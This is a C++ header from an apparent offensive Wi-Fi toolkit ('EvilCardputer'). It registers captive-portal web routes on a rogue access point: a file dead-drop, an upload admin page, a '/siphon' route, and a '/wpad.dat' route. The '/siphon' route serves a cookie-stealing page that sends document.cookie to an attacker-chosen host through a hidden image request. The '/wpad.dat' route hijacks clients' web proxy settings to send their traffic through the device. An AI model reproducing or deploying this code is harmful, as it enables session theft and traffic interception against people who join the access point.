#pragma once
// Miscellaneous main-portal captive routes ported 1:1 from the V1 monolith
// (EvilCardputer-v-1-5-9.ino). These are the SYNC `server.on(...)` versions that
// run on the global captive-portal WebServer (V2: g_srv, declared in
// captive_portal.h within namespace evil::portal_run_detail). This file is
// #included AFTER g_srv/storage()/wrapAdminPage() exist and only USES them.
//
// Routes (registered by registerMiscRoutes):
//   /dd-list   GET   HTML file listing of DD_BASE, links to /dd-get   (ino ~31183)
//   /dd-get    GET   ?f= streams a deaddrop file as attachment        (ino ~31221)
//   /dd-note   POST  msg= appends to notes.txt, 302 -> /dd-list        (ino ~31239)
//   /dd-upload POST  multipart upload (handleDeadDropUpload)           (ino ~31254/31079)
//   /dd-status GET   JSON {clients,uploads,downloads,notes,bytesIn,bytesOut} (ino ~31258)
//   /siphon    ANY   cookie-siphon HTML payload (handleCookieSiphoning) (ino ~4791/5196)
//   /wpad.dat  GET   PAC script pointing the proxy at the softAP IP     (ino ~5198)
//   /upload-ui GET   drag&drop multipart upload admin page              (ino ~5449)
//
// The main-portal dead drop keeps its OWN counters (file-static below): V1's live
// stats are owned by the WifiDeadDrop() module/ddUiTask, which does not exist on
// the main captive portal, so we track locally. Byte-faithful HTML/JSON.
//
// Dead-drop filename helpers (safeName / urlEncode / htmlEscape / mimeFromExt) and
// the BASE/NOTES paths are REUSED from src/modules/wifi/dead_drop.h (namespace
// evil::deaddrop) — they are inline + callable, mirroring V1 ddSafeName/ddUrlEncode/
// ddHtmlEscape/ddMimeFromExt and are path-traversal-safe.
#include <Arduino.h>
#include <WiFi.h>
#include <WebServer.h>
#include <FS.h>
#include "../../core/storage.h"
#include "../wifi/dead_drop.h"   // evil::deaddrop:: helpers + BASE/NOTES (reused)

namespace evil {
namespace portal_run_detail {

// DD_BASE in V1 == "/evil/deaddrop" == evil::deaddrop::BASE (reused).
// ---- V1 dead-drop counters (globals in the monolith; file-static here) ----
static unsigned long ddUploadsCount   = 0;
static unsigned long ddDownloadsCount = 0;
static unsigned long ddNotesCount     = 0;
static unsigned long ddBytesIn        = 0;
static unsigned long ddBytesOut       = 0;
static int           ddActiveTransfers = 0;  // in-flight uploads/downloads
static fs::File      ddUploadFile;           // V1 global upload handle

// ===================== /dd-list (GET) =====================
// V1 ino ~31183: HTML listing of every file under DD_BASE (incl. notes.txt in the
// sync version), each linked to /dd-get. 500 if the SD dir is not ready.
inline void handleDdList() {
  if (!g_srv) return;
  fs::File dir = storage().open(deaddrop::BASE, "r", false);
  if (!dir || !dir.isDirectory()) {
    if (dir) dir.close();
    g_srv->send(500, "text/plain", "SD not ready");
    return;
  }
  String html = "<!doctype html><html><head><meta charset='utf-8'>";
  html += "<meta name='viewport' content='width=device-width,initial-scale=1'>";
  html += "<title>Deposits</title><style>";
  html += "body{background:#0a0a0a;color:#e0e0e0;font-family:monospace;margin:20px;}";
  html += "h3{color:#ff00aa;text-shadow:0 0 8px #ff00aa;}";
  html += "a{color:#00b7ff;text-decoration:none;}a:hover{text-shadow:0 0 6px #00b7ff;}";
  html += "table{width:100%;border-collapse:collapse;margin-top:10px;}";
  html += "th,td{text-align:left;padding:6px;border-bottom:1px solid #222;}";
  html += "th{color:#0ff;font-size:14px;} td{font-size:13px;}";
  html += "</style></head><body>";
  html += "<h3>\xF0\x9F\x93\x82 Uploaded Files</h3>";
  html += "<table><tr><th>Name</th><th>Size</th></tr>";
  while (true) {
    fs::File f = dir.openNextFile();
    if (!f) break;
    if (!f.isDirectory()) {
      String base = f.name(); int p = base.lastIndexOf('/'); if (p >= 0) base = base.substring(p + 1);
      unsigned long sz = f.size();
      String sizeStr;
      if (sz > 1000000000) sizeStr = String((float)sz / 1000000000.0, 2) + " GB";
      else if (sz > 1000000) sizeStr = String((float)sz / 1000000.0, 2) + " MB";
      else if (sz > 1000) sizeStr = String((float)sz / 1000.0, 1) + " KB";
      else sizeStr = String(sz) + " B";
      html += "<tr><td><a href='/dd-get?f=" + deaddrop::urlEncode(base) + "'>" + deaddrop::htmlEscape(base) + "</a></td><td>" + sizeStr + "</td></tr>";
    }
    f.close();
  }
  dir.close();
  html += "</table><p><a href='/'>\xE2\xAC\x85 Back</a></p></body></html>";
  g_srv->send(200, "text/html", html);
}

// ===================== /dd-get (GET ?f=) =====================
// V1 ino ~31221: stream a deaddrop file as an attachment (sanitized name), with
// download/throughput accounting.
inline void handleDdGet() {
  if (!g_srv) return;
  if (!g_srv->hasArg("f")) { g_srv->send(400, "text/plain", "Missing f"); return; }
  String f = deaddrop::safeName(g_srv->arg("f"));
  String path = String(deaddrop::BASE) + "/" + f;
  if (!storage().exists(path.c_str())) { g_srv->send(404, "text/plain", "Not found"); return; }
  fs::File file = storage().open(path.c_str(), "r", false);
  if (!file) { g_srv->send(500, "text/plain", "Failed to open file"); return; }
  ddActiveTransfers++;
  size_t fileSize = file.size();
  String mime = deaddrop::mimeFromExt(f);
  g_srv->sendHeader("Content-Disposition", "attachment; filename=\"" + f + "\"; filename*=UTF-8''" + deaddrop::urlEncode(f));
  g_srv->streamFile(file, mime);
  file.close();
  ddDownloadsCount++;
  ddBytesOut += fileSize;
  if (ddActiveTransfers > 0) ddActiveTransfers--;
}

// ===================== /dd-note (POST msg=) =====================
// V1 ino ~31239: trim msg, append a line to notes.txt, redirect (302) to /dd-list.
inline void handleDdNote() {
  if (!g_srv) return;
  String msg = g_srv->arg("msg"); msg.trim();
  if (!storage().exists(deaddrop::BASE)) storage().mkdirs(deaddrop::BASE);
  if (msg.length() > 0) {
    if (storage().appendLine(deaddrop::NOTES, msg)) ddNotesCount++;
  }
  g_srv->sendHeader("Location", "/dd-list", true);
  g_srv->send(302, "text/plain", "");
}

// ===================== /dd-upload (POST multipart) =====================
// V1 handleDeadDropUpload (ino ~31079): chunked multipart write to DD_BASE with
// byte/transfer accounting. V1's `if (!ddActive) return;` guard is dropped (the
// main portal has no ddActive flag); replaced by a null-server guard.
inline void handleDeadDropUpload() {
  if (!g_srv) return;
  HTTPUpload& upload = g_srv->upload();

  if (upload.status == UPLOAD_FILE_START) {
    String safe = deaddrop::safeName(upload.filename);
    String path = String(deaddrop::BASE) + "/" + safe;
    storage().mkdirs(deaddrop::BASE);
    ddUploadFile = storage().open(path.c_str(), "w", true);
    if (ddUploadFile) {
      ddActiveTransfers++;
      Serial.printf("[DD] Upload start: %s\n", path.c_str());
    }
  } else if (upload.status == UPLOAD_FILE_WRITE) {
    if (ddUploadFile) {
      ddUploadFile.write(upload.buf, upload.currentSize);
      ddBytesIn += upload.currentSize;
    }
  } else if (upload.status == UPLOAD_FILE_END) {
    if (ddUploadFile) {
      ddUploadFile.close();
      ddUploadsCount++;
    }
    if (ddActiveTransfers > 0) ddActiveTransfers--;
    Serial.println(F("[DD] Upload done."));
  } else if (upload.status == UPLOAD_FILE_ABORTED) {
    if (ddUploadFile) ddUploadFile.close();
    if (ddActiveTransfers > 0) ddActiveTransfers--;
    Serial.println(F("[DD] Upload aborted."));
  }
}

// ===================== /dd-status (GET) =====================
// V1 ino ~31258: live stats as JSON (clients = current softAP stations).
inline void handleDdStatus() {
  if (!g_srv) return;
  String json = "{\"clients\":" + String(WiFi.softAPgetStationNum()) +
                ",\"uploads\":" + String(ddUploadsCount) +
                ",\"downloads\":" + String(ddDownloadsCount) +
                ",\"notes\":" + String(ddNotesCount) +
                ",\"bytesIn\":" + String(ddBytesIn) +
                ",\"bytesOut\":" + String(ddBytesOut) + "}";
  g_srv->send(200, "application/json", json);
}

// ===================== /siphon (ANY) =====================
// V1 handleCookieSiphoning (ino ~4791): returns a tracking page that posts
// document.cookie to /logcookie on the chosen ?domain=. Byte-faithful payload +
// headers. (/logcookie itself is already ported as handleLogCookie.)
inline void handleCookieSiphoning() {
  if (!g_srv) return;
  String paramDomain = g_srv->arg("domain");
  if (paramDomain.isEmpty()) {
    paramDomain = "UnknownDomain";
  }

  String payload = R"rawliteral(
<!DOCTYPE html>
<html>
  <head>
    <meta charset="UTF-8">
    <title>Cookie Siphoning</title>
  </head>
  <body>
    <script>
      document.addEventListener("DOMContentLoaded", function() {
        try {
          const cookies = document.cookie;
          if (cookies) {
            const img = document.createElement('img');
            img.style.display = 'none';
            img.src = `http://${encodeURIComponent(')rawliteral" + paramDomain + R"rawliteral(')}/logcookie?cookies=${encodeURIComponent(cookies)}&domain=${encodeURIComponent(')rawliteral" + paramDomain + R"rawliteral(')}`;
            document.body.appendChild(img);
          }
        } catch (error) {
          console.error('Error siphoning cookies:', error);
        }
      });
    </script>
  </body>
</html>
)rawliteral";

  g_srv->sendHeader("Content-Type", "text/html; charset=UTF-8");
  g_srv->sendHeader("Server", "EvilTap/1.0 7h30th3r0n3/0.1");
  g_srv->sendHeader("Cache-Control", "public, max-age=99936000");
  g_srv->sendHeader("Expires", "Sat, 26 Jul 2040 05:00:00 GMT");
  g_srv->sendHeader("Last-Modified", "Tue, 15 Nov 1994 12:45:26 GMT");
  g_srv->sendHeader("Access-Control-Allow-Origin", "*");

  g_srv->send(200, "text/html", payload);
}

// ===================== /wpad.dat (GET) =====================
// V1 ino ~5198: PAC script pointing clients at the softAP as proxy. V1 used
// `ipAP.toString()`; V2 uses WiFi.softAPIP().toString() (same value).
inline void handleWpad() {
  if (!g_srv) return;
  String ap = WiFi.softAPIP().toString();
  String pac = "function FindProxyForURL(url, host) { return \"PROXY " + ap + ":80; DIRECT\"; }";
  g_srv->send(200, "application/x-ns-proxy-autoconfig", pac);
  Serial.println(String("[+] WPAD sent with proxy ") + ap + ":80");
}

// ===================== /upload-ui (GET) =====================
// V1 ino ~5449: drag&drop multipart upload admin page (POSTs to /upload?directory=).
// V1 gated this with guardAdmin(); V2 keeps that gate (the call below is V1-faithful).
// wrapAdminPage() is the V2 helper (exists) and ships the matching CSS (#dropZone/#fileList/
// #progressBar/#progressFill/#doneBox) used below.
inline void handleUploadUi() {
    if (!guardAdmin()) return;  /* V1 admin auth gate */
  if (!g_srv) return;
  String content;
  content += F("<div class='row'><select id='dirSelect'><option value='loading'>Loading...</option></select></div>");
  content += F("<div id='dropZone'>Drag & Drop file here</div>");
  content += F("<input type='file' id='fileInput' multiple>");
  content += F("<div id='fileList'></div>");
  content += F("<div id='progressBar'><div id='progressFill'></div></div>");
  content += F("<div id='doneBox'>Upload complete</div>");
  content += F("<div class='actions'><a class='btn p' href='#' id='uploadBtn'>Upload</a></div>");
  content += F("<script>");
  content += F("let filesToUpload=[];\n");
  content += F("fetch('/list-directories').then(r=>r.text()).then(t=>{const s=document.getElementById('dirSelect');s.innerHTML='';t.split('\\n').forEach(d=>{if(d.trim()!==''){let o=document.createElement('option');o.value=d;o.textContent=d;s.appendChild(o);}});});\n");
  content += F("function addFiles(flist){for(let f of flist){filesToUpload.push(f);}refreshList();}\n");
  content += F("function refreshList(){let h='';filesToUpload.forEach((f)=>{h+='\xE2\x80\xA2 '+f.name+' ('+f.size+' bytes)<br>';});document.getElementById('fileList').innerHTML=h;}\n");
  content += F("document.getElementById('fileInput').addEventListener('change',function(){addFiles(this.files);});\n");
  content += F("const drop=document.getElementById('dropZone');drop.addEventListener('dragover',e=>{e.preventDefault();drop.classList.add('dragover');});drop.addEventListener('dragleave',()=>drop.classList.remove('dragover'));drop.addEventListener('drop',e=>{e.preventDefault();drop.classList.remove('dragover');addFiles(e.dataTransfer.files);});\n");
  content += F("document.getElementById('uploadBtn').addEventListener('click',function(e){e.preventDefault();if(filesToUpload.length===0){alert('No files selected.');return;}let dir=document.getElementById('dirSelect').value;let i=0;function next(){if(i>=filesToUpload.length){document.getElementById('doneBox').style.display='block';document.getElementById('progressFill').style.width='0%';return;}let file=filesToUpload[i];let fd=new FormData();fd.append('file',file);let x=new XMLHttpRequest();x.open('POST','/upload?directory='+encodeURIComponent(dir),true);x.upload.onprogress=function(e){if(e.lengthComputable){let p=(e.loaded/e.total)*100;document.getElementById('progressFill').style.width=p+'%';}};x.onload=function(){if(x.status===200){i++;setTimeout(()=>{document.getElementById('progressFill').style.width='0%';next();},150);}else{alert('Upload failed for '+file.name);}};x.send(fd);}next();});\n");
  content += F("</script>");
  g_srv->send(200, "text/html", wrapAdminPage("Upload Files", content));
}

// ===================== registration =====================
// EXACT V1 methods. /siphon in V1 is `server.on("/siphon", handler)` = HTTP_ANY
// (no method), so it is registered for all methods here too.
inline void registerMiscRoutes(WebServer& s) {
  s.on("/dd-list",   HTTP_GET,  handleDdList);
  s.on("/dd-get",    HTTP_GET,  handleDdGet);
  s.on("/dd-note",   HTTP_POST, handleDdNote);
  s.on("/dd-upload", HTTP_POST, []() { g_srv->send(200, "text/plain", "OK"); }, handleDeadDropUpload);
  s.on("/dd-status", HTTP_GET,  handleDdStatus);
  s.on("/siphon",    handleCookieSiphoning);   // V1: HTTP_ANY (no method specified)
  s.on("/wpad.dat",  HTTP_GET,  handleWpad);
  s.on("/upload-ui", HTTP_GET,  handleUploadUi);
}

}  // namespace portal_run_detail
}  // namespace evil
